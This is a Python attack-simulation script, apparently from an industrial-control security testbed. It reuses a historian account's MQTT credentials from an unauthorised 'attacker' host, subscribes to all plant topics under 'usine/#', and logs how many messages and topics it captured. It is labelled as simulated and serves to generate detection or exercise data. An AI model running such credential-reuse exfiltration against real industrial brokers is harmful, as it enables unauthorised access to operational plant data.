#!/usr/bin/env python3
"""Process data theft over MQTT FROM THE ATTACKER CONTAINER.

Uninventoried host reusing the historian credentials (global read account); simulated testbed only.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import secrets
import sys
import time
from datetime import datetime, timezone

import paho.mqtt.client as mqtt


def mqtt_client_id(compte: str, default: str) -> str:
    """MQTT client identifier: common `<account>-<4 hex>` dictionary in v3, otherwise the historical identifier."""
    if os.environ.get("MQTT_CLIENT_SUFFIXE", "") == "aleatoire":
        return f"{compte}-{secrets.token_hex(2)}"
    return default


BROKER = os.environ.get("BROKER", "172.30.30.10")
PORT = int(os.environ.get("PORT", "1883"))


def mot_of_passe(secret: str, compte: str) -> str:
    return hashlib.sha256(f"{secret}:{compte}".encode()).hexdigest()[:24]


def trace(**kw) -> None:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)


def main() -> None:
    a = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    a.add_argument("--compte", default="historian")
    a.add_argument("--sujet", default="usine/#")
    a.add_argument("--duree", type=float, default=60.0)
    o = a.parse_args()

    secret = os.environ.get("MQTT_SECRET")
    if not secret:
        trace(action="exfiltration_mqtt", resultat="erreur", detail="MQTT_SECRET manquant")
        sys.exit(2)

    received = {"messages": 0, "sujets": set(), "connecte": False}

    def on_connect(cl, _ud, _fl, rc, _pr):
        received["connecte"] = (rc == 0)
        if rc == 0:
            cl.subscribe(o.sujet, qos=0)

    def on_message(_cl, _ud, msg):
        received["messages"] += 1
        received["sujets"].add(msg.topic)

    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=mqtt_client_id(o.compte, f"exfil-{os.getpid()}"),
                    clean_session=True)
    c.username_pw_set(o.compte, mot_of_passe(secret, o.compte))
    c.on_connect, c.on_message = on_connect, on_message
    c.connect_async(BROKER, PORT, keepalive=30)
    c.loop_start()

    for _ in range(30):
        if received["connecte"]:
            break
        time.sleep(0.5)
    if not received["connecte"]:
        c.loop_stop()
        trace(action="exfiltration_mqtt", compte=o.compte, resultat="echec_connexion")
        sys.exit(3)

    time.sleep(o.duree)
    c.disconnect()
    c.loop_stop()
    trace(action="exfiltration_mqtt", compte=o.compte, sujet=o.sujet,
          source="hote_non_autorise", messages=received["messages"],
          topics_distinct=len(received["sujets"]), resultat="ok")


if __name__ == "__main__":
    main()
